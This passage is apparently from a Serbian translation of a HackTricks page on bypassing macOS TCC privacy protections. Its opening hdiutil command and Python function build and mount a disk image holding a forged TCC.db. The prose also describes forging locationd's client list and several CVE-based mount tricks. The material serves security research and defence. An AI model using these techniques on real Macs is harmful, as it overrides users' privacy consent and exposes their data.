# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Pogledajte **celokupan eksploat** u [**originalnom detaljnom izveštaju**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Kao što je objašnjeno u [originalnom detaljnom izveštaju](https://www.kandji.io/blog/macos-audit-story-part2), ovaj CVE je zloupotrebio `diskarbitrationd`.<sup>[[16]](#references)</sup>

Funkcija `DADiskMountWithArgumentsCommon` iz javnog okvira `DiskArbitration` obavljala je bezbednosne provere. Međutim, bilo ih je moguće zaobići direktnim pozivanjem `diskarbitrationd`, a time i upotrebom elemenata `../` u putanji i simboličkih veza.

To je napadaču omogućilo proizvoljno montiranje na bilo kojoj lokaciji, uključujući i preko TCC baze podataka, zahvaljujući ovlašćenju `com.apple.private.security.storage-exempt.heritable` procesa `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>automatsko prepoznavanje govora

Alat **`/usr/sbin/asr`** omogućavao je kopiranje celog diska i njegovo montiranje na drugom mestu, zaobilazeći TCC zaštitu.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Lokacijske usluge

Lokacijske usluge se **ne** čuvaju u TCC bazi podataka kao druge usluge. Njima upravlja `locationd`, koji održava sopstvenu listu dozvoljenih u **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Svaki unos je ključan prema klijentu (ID paketa ili putanja do izvršne datoteke) i sadrži polja kao što su `Authorized`, `BundleId`, `Executable` i `Registered`.<sup>[[4]](#references)</sup>

Sama datoteka `clients.plist` zaštićena je pomoću Sandbox/TCC i ne može se uređivati čak ni kao root — ali **`/var/db/locationd/` direktorijum nije bio zaštićen od montiranja**. Dakle, napadač koji radi kao root mogao bi da napravi sliku diska sa sopstvenom datotekom `clients.plist` (u kojoj je njegov binarni fajl označen kao `Authorized`), montira je preko direktorijuma i ponovo pokrene `locationd` kako bi falsifikovana lista dozvoljenih počela da važi.<sup>[[3]](#references)</sup>

> [!TIP]
> Ovo je isti obrazac kao kod prethodnih zaobilaženja TCC-a pomoću `hdiutil`/`mount`: *datoteka* je zaštićena, ali *direktorijum u kojem se nalazi* nije, pa se zamenjuje ceo direktorijum umesto datoteke.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Preko aplikacija koje se pokreću pri pokretanju


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Preko komande grep

U nekoliko slučajeva datoteke će čuvati osetljive informacije, poput imejl adresa, telefonskih brojeva i poruka, na nezaštićenim lokacijama (što se kod kompanije Apple smatra ranjivošću).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Simulirani klikovi

Ovo više ne funkcioniše, ali [**ranije jeste**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1):

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Još jedan način pomoću [**događaja CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [CVE-2020–9934: Zaobilaženje macOS okvira Transparency, Consent, and Control (TCC)](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Slučajno i namerno zaobilaženje zaštite privatnosti korisnika u macOS-u pomoću TCC-a](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Zaobilaženje TCC lokacijskih usluga (izvorni izveštaj)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Gde je Carmen Sandiego: Zloupotreba lokacijskih usluga u macOS-u](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs — CVE-2024-44131: заобилажење TCC-а краде податке са iCloud-а](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (promenljive okruženja SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Dozvola za promenljive okruženja DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Notarizacija: ojačano okruženje za izvršavanje](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [U zlonamernom softveru XCSSET otkriveno zaobilaženje TCC-a nultog dana](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: „Šta se desi na vašem Macu, ostaje na iCloud-u kompanije Apple?!“ - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Nova ranjivost u macOS-u, „powerdir“, mogla bi da omogući neovlašćen pristup korisničkim podacima](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Promena matičnog direktorijuma i zaobilaženje TCC-a, odnosno CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Puštanje muzike i zaobilaženje TCC-a, poznatog i kao CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Kako opljačkati (Fire)fox](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 – Zaobilaženje TCC-a pomoću Telegrama u macOS-u](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji – Otkrivanje Apple ranjivosti: revizija diskarbitrationd i storagekitd, 2. deo](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle – Objective by the Sea v2.0: sintetički klikovi i CoreGraphics presretanje događaja](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking – dokaz koncepta](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow – Podešavanje promenljivih okruženja u OS X-u](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit – CVE-2020-9771: zaobilaženje TCC-a i eskalacija privilegija pomoću mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit – CVE-2021-30808: zaobilaženje TCC-a montiranjem preko TCC baze podataka](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Više od 20 načina za zaobilaženje mehanizama privatnosti u macOS-u](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Pobeda protiv TCC-a – više od 20 novih načina za zaobilaženje mehanizama privatnosti u macOS-u](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Od Spotlighta do Apple Intelligence-a — zloupotreba 0day ranjivosti za krađu podataka koji pokreću macOS AI](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
